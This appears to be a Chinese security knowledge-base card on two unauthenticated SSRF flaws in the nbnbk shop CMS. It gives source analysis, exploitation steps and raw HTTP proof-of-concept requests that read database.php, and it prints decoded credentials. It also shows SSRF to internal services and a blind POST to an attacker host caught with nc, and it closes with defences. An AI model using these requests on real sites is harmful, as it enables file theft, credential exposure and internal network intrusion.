---
id: web-generic-ssrf-nbnbk-getfilebinary-curl-upload
title: nbnbk 商城两处未授权 SSRF：getFileBinary 的 file_get_contents($_REQUEST[url]) 回显任意文件/内网响应，curl_upload_image 盲 POST 到任意 url
type: scenario
domain: web
path: web/generic/ssrf
technique: nbnbk-getfilebinary-curl-upload-ssrf
aliases:
- nbnbk SSRF
- getFileBinary 任意文件读取
- file_get_contents url 参数
- curl_upload_image SSRF
- 商城 CMS SSRF
tags:
- php
- thinkphp
- cms
- ssrf
- file-read
- curl
- base64
- unauth
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T02:07:04+08:00'
  notes: 已对照原文与32张图核对：getFileBinary 的 file_get_contents($_REQUEST[url]) + base64/chunk_split 源码（图20/21）一致，图22 读 ../application/database.php，图24 解码得 password pass@!123/hostport 8889；图25-27 用 127.0.0.1:8088 内网服务验证回显型 SSRF；curl_upload_image 的 curl_init($url)/curl_file_create/CURLOPT_POSTFIELDS/curl_exec 源码（图29）一致，图30 请求返回 500 但图31/32 nc 收到服务器发出的 multipart POST，盲 SSRF 成立。未验证点：未本地复现；frontmatter 无 sources/source_url。
---

## 一句话结论

nbnbk 商城有两处未授权 SSRF：`POST /api/Index/getFileBinary` 把 `$_REQUEST['url']` 直接交给 `file_get_contents()`，读到的内容 `base64_encode` 后放在 JSON `data` 返回——既能用相对路径/绝对路径读取服务器任意文件（文章读 `../application/database.php` 拿到数据库口令），也能请求内网 HTTP 服务并回显响应；`POST /api/Image/curl_upload_image` 把 `url` 交给 `curl_init/curl_exec` 并向其 POST 攻击者指定的 multipart 文件，响应虽 500 但服务器请求已发出，构成盲 SSRF。

## 原理

- **getFileBinary（有回显的文件读取 + SSRF）**：`application/api/controller/Index.php` 的 `getFileBinary()` 只有两行：`$str = file_get_contents($_REQUEST['url']); Util::echo_json(ReturnData::create(ReturnData::SUCCESS, chunk_split(base64_encode($str))));`。`url` 未做协议/路径限制：
  - `url=../application/database.php`（相对 Web 入口）读取数据库配置；内容 base64 后放在 `data` 字段，`chunk_split` 每 76 字节插入 `\r\n`，去掉换行后 Base64 解码即明文；
  - `url=http://127.0.0.1:8088/index.php` 触发 SSRF，内网页面内容同样被 base64 回显；`file://`、`php://filter` 等 PHP 流也可按 `file_get_contents` 支持情况读取。
  - 接口未见 access_token 校验，请求可直接发送。
- **curl_upload_image（盲 SSRF + 任意文件外发）**：`application/api/controller/Image.php` 的 `curl_upload_image($url,$file)` 执行 `curl_init($url)`、`curl_file_create($file['tmp_name'],$file['type'],$file['name'])`、`CURLOPT_POST=1`、`CURLOPT_POSTFIELDS=$data`、`curl_exec($ch)`。`url` 来自请求，file 数组 `tmp_name/type/name` 也来自请求（文章用占位值 `1`）；服务端会把一个 multipart POST 发到任意地址，可用于打内网 HTTP 接口/探测，攻击机监听 8088 可收到完整请求（文章 nc 抓到 POST / HTTP/1.1 与 multipart 体）。
- **为什么成立**：把「文件转二进制流」实现成对用户 URL 的 `file_get_contents`，等于同时开放任意文件读取与 SSRF；curl 上传功能不限制目标地址与协议，且两者都没有鉴权/来源校验。

## 触发条件

- 目标为 nbnbk 商城（ThinkPHP 5.0.24），`/api/Index/getFileBinary` 与 `/api/Image/curl_upload_image` 可访问且未鉴权；
- getFileBinary 依赖 `allow_url_fopen=On`（默认）才能读 http；文件路径读取不受此限；
- 攻击机/内网目标可被服务器访问（curl_upload_image 用于盲打时）。

## 利用步骤

1. 读配置：`POST /api/Index/getFileBinary`，`url=../application/database.php`，取 JSON `data`。
2. 去掉 `data` 中的 `\r\n`（Chrome 控制台 `a.replaceAll('\r\n','')` 或脚本），Base64 解码得到源码/配置，文章从 `database.php` 解出 `hostname=127.0.0.1`、`database=nbnbk`、`username=root`、`password=pass@!123`、`hostport=8889`。
3. SSRF 回显：`url=http://127.0.0.1:8088/index.php` 读取内网 HTTP 服务响应；可换内网地址/端口探测。
4. 盲 SSRF：`POST /api/Image/curl_upload_image`，`url=http://攻击机:8088`，`file[tmp_name]=1&file[type]=1&file[name]=1`；在攻击机用 nc 监听可收到服务器发出的 multipart POST。可用于向内网接口发起 POST（带可控文件名/内容占位）。

## PoC

```http
POST /api/Index/getFileBinary HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 31

url=../application/database.php
```

响应：`{"code":0,"msg":"操作成功","data":"PD9waHAK...（base64）..."}`，去 `\r\n` 后 Base64 解码。

```http
POST /api/Index/getFileBinary HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 35

url=http://127.0.0.1:8088/index.php
```

响应 `data` 为内网页面内容的 Base64（文章解出 `echo 'hellophpworld'`）。

```http
POST /api/Image/curl_upload_image HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 68
Connection: close

url=http://127.0.0.1:8088&file[tmp_name]=1&file[type]=1&file[name]=1
```

响应 500，但攻击机 `nc -lvp 8088` 收到服务器发出的 `POST / HTTP/1.1` 与 multipart 数据。

## 变体与关联

- **同站写文件链**：`download_img` 的 curl+fopen 任意写（[[web-php-rce-nbnbk-download-img-curl-fopen-webshell]]）与本卡共用 `curl` 能力，但目标是写文件 getshell；本卡是无回显 POST。
- **token 登录绕过**：`wx_login` 仅凭 openid 签发 token（[[web-generic-auth-nbnbk-wx-login-openid-token-issue]]）；getFileBinary 本身未鉴权，无需 token。
- **通用 SSRF 深化**：回显型 `file_get_contents` 可直接读云元数据/内网接口；盲 SSRF 可用 gopher（若 curl 允许）或 POST 打内网表单。

## 检测与防御

- 禁止把用户 URL 直接传给 `file_get_contents`/curl：限制协议（仅 http/https）、域名/IP 白名单，解析后校验并阻断内网/元数据地址；
- 关闭不必要的 `allow_url_fopen`；文件读取功能改为固定目录 + 白名单文件名，不接受路径；
- 上传/下载接口加鉴权；curl 目标地址与 POST 数据做校验；
- 监控出站请求、Web 进程访问内网地址与对 `getFileBinary` 的异常调用；WAF 检测 url 参数中的内网地址与伪协议。
